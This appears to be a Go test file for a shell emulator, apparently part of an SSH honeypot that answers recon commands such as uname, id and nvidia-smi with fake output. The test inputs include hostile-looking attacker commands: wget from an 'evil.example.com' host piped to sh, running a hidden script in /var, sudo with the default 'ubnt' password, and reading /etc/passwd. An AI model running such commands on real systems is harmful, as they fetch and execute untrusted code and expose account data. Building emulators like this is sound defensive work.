package shell

import (
	"strings"
	"testing"
)

func TestSplitBySemicolonOutsideQuotes(t *testing.T) {
	got := SplitBySemicolonOutsideQuotes("a; b 'x;y'; \"z;w\"")
	if len(got) != 3 || got[0] != "a" || got[1] != " b 'x;y'" || got[2] != ` "z;w"` {
		t.Fatalf("unexpected split: %#v", got)
	}
}

func TestSplitCommandLine(t *testing.T) {
	got := SplitCommandLine(`cd /tmp && wget http://a.com/x; echo "a|b" | sh || true`)
	want := []string{"cd /tmp ", " wget http://a.com/x", ` echo "a|b" `, " sh ", " true"}
	if len(got) != len(want) {
		t.Fatalf("got %#v, want %#v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Fatalf("part %d = %q, want %q", i, got[i], want[i])
		}
	}
}

func TestEmulateCommand(t *testing.T) {
	p := personas[0]
	cases := []struct {
		line, user, hostname, want string
	}{
		{"whoami", "bot", "box", "bot\n"},
		{"uname -m", "bot", "box", "x86_64\n"},
		{"uname", "bot", "box", "Linux\n"},
		{"hostname", "bot", "box", "box\n"},
		{"cat /etc/hostname", "bot", "box", "box\n"},
		{"echo ARCH:; cat /dev/null > /tmp/x", "bot", "box", "ARCH:x86_64\n"},
		{"cd /tmp; pwd", "bot", "box", "/home/bot\n"},
		{"nproc", "bot", "box", "4\n"},
		{"unknowncmd", "bot", "box", "bash: unknowncmd: command not found\n"},
		{`echo -e "\x6F\x6B"`, "bot", "box", "ok\n"},
		{"echo > /var/.b && sh /var/.b", "bot", "box", ""},
		{"uname -m | awk '{printf $1}'", "bot", "box", "x86_64"},
		{"cat /etc/os-release | grep PRETTY_NAME", "bot", "box", `PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"` + "\n"},
		{"echo aGVsbG8= | base64 -d", "bot", "box", "hello"},
		{"id", "root", "box", "uid=0(root) gid=0(root) groups=0(root)\n"},
		{"pwd", "root", "box", "/root\n"},
	}
	for _, tc := range cases {
		if got := EmulateCommand(tc.line, tc.user, tc.hostname, p); got != tc.want {
			t.Errorf("EmulateCommand(%q) = %q, want %q", tc.line, got, tc.want)
		}
	}

	if got := EmulateCommand("uname -a", "bot", "box", p); !strings.Contains(got, "box") || !strings.Contains(got, p.KernelRelease) {
		t.Errorf("uname -a = %q", got)
	}
	if got := EmulateCommand("uname -s -v -n -r -m", "bot", "box", p); !strings.Contains(got, "Linux box") || !strings.Contains(got, p.Arch) {
		t.Errorf("uname multi = %q", got)
	}
	if got := EmulateCommand("cat /etc/os-release", "bot", "box", p); !strings.Contains(got, `PRETTY_NAME="Debian GNU/Linux 12`) {
		t.Errorf("os-release = %q", got)
	}
	if got := EmulateCommand("systemd-detect-virt", "bot", "box", p); got != "kvm\n" {
		t.Errorf("virt = %q", got)
	}
	if got := EmulateCommand("wget http://evil.example.com/a.sh", "bot", "box", p); got == "" {
		t.Error("wget produced no output")
	}
	if got := EmulateCommand("echo hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("echo = %q", got)
	}
	nvidia := personas[3]
	if got := EmulateCommand("nvidia-smi -q | grep 'Product Name' | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9,$10,$11}'", "bot", "box", nvidia); !strings.Contains(got, "GTX 1080") {
		t.Errorf("nvidia pipeline = %q", got)
	}
	if got := EmulateCommand("nvidia-smi", "bot", "box", p); !strings.Contains(got, "command not found") {
		t.Errorf("nvidia-smi on intel = %q", got)
	}
	if got := EmulateCommand("lspci | egrep VGA", "bot", "box", p); !strings.Contains(got, "VGA compatible controller") {
		t.Errorf("lspci grep = %q", got)
	}
	if got := EmulateCommand(`echo 'ubnt' | sudo -S sh -c 'cd /tmp; echo ok'`, "bot", "box", p); got != "ok\n" {
		t.Errorf("sudo sh -c = %q", got)
	}
	if got := EmulateCommand("printf '%s\\n' hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("printf = %q", got)
	}
	if got := EmulateCommand("cat /etc/passwd | grep root | cut -d: -f1", "bot", "box", p); got != "root\n" {
		t.Errorf("passwd pipeline = %q", got)
	}
	if got := EmulateCommand("echo AAAA | wc -c", "bot", "box", p); got != "5\n" {
		t.Errorf("wc = %q", got)
	}
}
